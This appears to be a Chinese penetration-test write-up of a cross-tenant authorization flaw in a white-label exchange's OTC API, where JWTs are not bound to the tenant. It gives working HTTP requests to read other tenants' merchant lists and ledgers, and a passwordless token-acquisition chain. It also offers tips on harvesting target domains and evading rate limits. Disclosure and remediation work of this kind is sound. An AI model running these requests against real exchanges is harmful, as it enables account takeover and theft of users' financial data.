# 白标交易所 OTC 微服务：JWT 未绑定租户，租户上下文由 Host 决定

## 0. 结论

同一套 `/otc/**` 微服务以多个白标域名（宿主）对外提供，每个宿主固定绑定一个租户；
但服务端对 RS256 JWT **只验签名与有效期，不校验 token 里的租户与当前 Host 绑定的租户是否一致**。

因此：
- 在宿主 A（tenant=3）签发的令牌，原样打到宿主 B（tenant=1）即可读 B 的 OTC 数据；
- 客户端传的 `Tenantid` 头**完全被忽略**，改 1/2/3/99999 返回体逐字节不变；
- 租户上下文的唯一来源是 HTTP `Host`（= 网关路由到的租户）。

可读面（本次实证）：`/otc/advertising/list`（含商户真名、merchantId）、`/otc/order/list`、
`/otc/balance/list`（各币种余额）、`/otc/balance/history`（逐笔资金变动）。

## 1. 前置条件

1. **任一白标宿主上的合法会话 JWT**。只要签发宿主与目标宿主共用同一 OTC 后端。
   本族产品的免口令登录链（免短信码，reset/first 拿 prefixAuth 票据 + 占位 googleCode 换 token）：
   ```http
   POST /uc/p/reset/first HTTP/1.1
   Content-Type: application/x-www-form-urlencoded

   username=<手机号>&telCountryCode=86
   → 200 {"code":-10024,"msg":"<uuid>#<手机号>_3","data":"86#<手机号>"}

   POST /uc/p/login/second HTTP/1.1
   Content-Type: application/x-www-form-urlencoded

   prefixAuth=<上一步 msg 整串>&googleCode=000000
   → 200 {"code":0,"data":{"ticket":"","token":"eyJhbGciOiJSUzI1NiJ9..."}}
   ```
   （更多账号获取链见同族条目：aeget-uc-p-reset-second-no-phonecode-any-account-takeover）
2. **目标宿主名**：同族白标的其它域名。可从证书 SAN、静态资源域、前端 bundle 里的 api base
   批量收集；它们通常 DNS 泛解析到同一批 ingress/EIP（不同域名不同 A 记录也可能同后端）。
3. 请求头：
   ```
   Authorization: Bearer <JWT>
   Platform: web
   Tenantid: 3          # 任意值，实测不影响结果
   User-Agent: Mozilla/5.0 ...
   ```

## 2. 复现步骤

### 2.1 在签发宿主上取基线

```http
GET /otc/advertising/list?pageNo=1&pageSize=10 HTTP/1.1
Host: <宿主A>            # 令牌签发域，本例 tenant 3
Authorization: Bearer <TOKEN>
Tenantid: 3
Platform: web
```
期望 `200`，`data.data[].tenantId` 全 = 3（本例 12748B / total=12 / merchantId ∈ {56,61,62,65,66,107}）。

### 2.2 换到另一白标宿主（核心一发）

```http
GET /otc/advertising/list?pageNo=1&pageSize=10 HTTP/1.1
Host: <宿主B>            # 另一租户域，本例 tenant 1
Authorization: Bearer <同一 TOKEN>
Tenantid: 3
Platform: web
```
期望 `200`，`data.data[].tenantId` 全 = 1，`merchantId` 集合与 2.1 完全不相交
（本例 20098B / total=19 / merchantId ∈ {51,67,69,82,84,85,86,87}）。
→ token 里 tenant=3，却读到了 tenant=1 的数据 = 跨租户。

### 2.3 证明 `Tenantid` 头被忽略

对两个宿主分别发 `Tenantid: 1 / 2 / 3 / 99999` 四次，记录 `size_download` 与数据集：
四次完全一致 → 头是装饰品，租户由 Host 决定。

### 2.4 资金面同 token 直接可读

```http
GET /otc/balance/list HTTP/1.1
Host: <宿主A>
Authorization: Bearer <TOKEN>

GET /otc/balance/history?pageNo=1&pageSize=3 HTTP/1.1
Host: <宿主B>
Authorization: Bearer <TOKEN>
```
分别回 `{"coinType":"USDT","coinAmount":0.27,...}` 与逐笔
`{"businessType":"exchange","availableAmountChange":"-0.1","availableAfterChange":"0.27"}`。
（注意：余额/流水按 token 里的 userId 取数，跨宿主读的是**同一 userId 在另一租户下的账本**，
这点与广告列表的"读他人数据"性质不同，需在报告中区分。）

### 2.5 阴性对照（必做）

```http
GET /otc/advertising/list HTTP/1.1
Host: <宿主B>
Platform: web
# 无 Authorization
→ 403 size=0

GET /otc/rndzzz9987 HTTP/1.1
Host: <宿主B>
→ Spring 404 {"status":404,...}
```
`/otc/**` 前缀在网关层整段拦未认证请求（不是后端兜底 200），所以 2.2 的 200 是真命中。

### 2.6 反证「不是伪造签名」

- 改 JWT payload 里 userId、或改 `alg: none` → 两宿主均 `403 size=0`（签名真实校验）。
  → 本洞是**授权语义缺陷**（token 未绑定租户），不是签名绕过。
- 服务端强制用 token 的 userId 取数：`/otc/order/list?userId=<别人>` 与无参响应逐字节相同。

## 3. 判据速查

| 现象 | 判定 |
|------|------|
| 宿主 A 令牌 → 宿主 B `/otc/*` 返回 200 且 tenantId 变为 B 的租户 | 跨租户成立 |
| `Tenantid` 改任意值响应字节数不变 | 租户头未被服务端采信 |
| 匿名同路径 403/0B | 鉴权确实存在，200 不是兜底 |
| 改签名/alg → 403 | 不是签名伪造，是租户绑定缺失 |

## 4. 常见失败原因

- **两宿主不共后端**：只是同名业务的两套部署，token 会被拒（401/403）。判定方法：
  先用同一公开接口（如 `/otc/advertising/list` 匿名）比对 403 响应头/Server/网关指纹，
  再在宿主 A、B 上同一 token 各打一次，比较 `tenantId` 是否随宿主变化。
- **403 size=0**：漏 `Authorization`，或漏 `Platform`/`Tenantid` 任一头导致网关路由失败。
- **全站 404 / SPA 外壳**：Host 打到了前端站，不是 OTC 后端域。
- **token 过期**：RS256 exp 通常 ~1 天，重新走 2.1 的免口令链。
- **出口限流**：同一出口高频会出现 403/空体，换节点后同请求恢复 —— 别误判为端点消失。

## 5. 影响与延伸

- 白标体系下，租户隔离形同虚设：**任一白标租户的普通用户**即可读其它白标的 OTC 商户名录
  （含 merchantId、真名）、挂单、以及自己在该租户下的账本。
- 结合同族 OTC 水平越权面（`/otc/order/getReceipt` 吐对手方银行卡、`/otc/user/statistic`
  按 userId 遍历画像），跨租户 + 跨用户叠加可做全白标体系的商户/资金情报测绘。
- 提币/下单类写接口若同样只校验 JWT 不校验租户，则跨白标构造资金操作成为可能 ——
  本轮未在写接口上验证，需单独确认。

## 6. 修复建议

网关在验签后必须把 `token.tenantId` 与路由解析出的 Host→tenant 做一致性校验，
不一致直接 403；不要依赖客户端 `Tenantid` 头；JWT claim 里显式带 tenant 并纳入签名语义；
对 `/otc/**` 统一在边缘做租户绑定断言，而非只做"有没有 JWT"。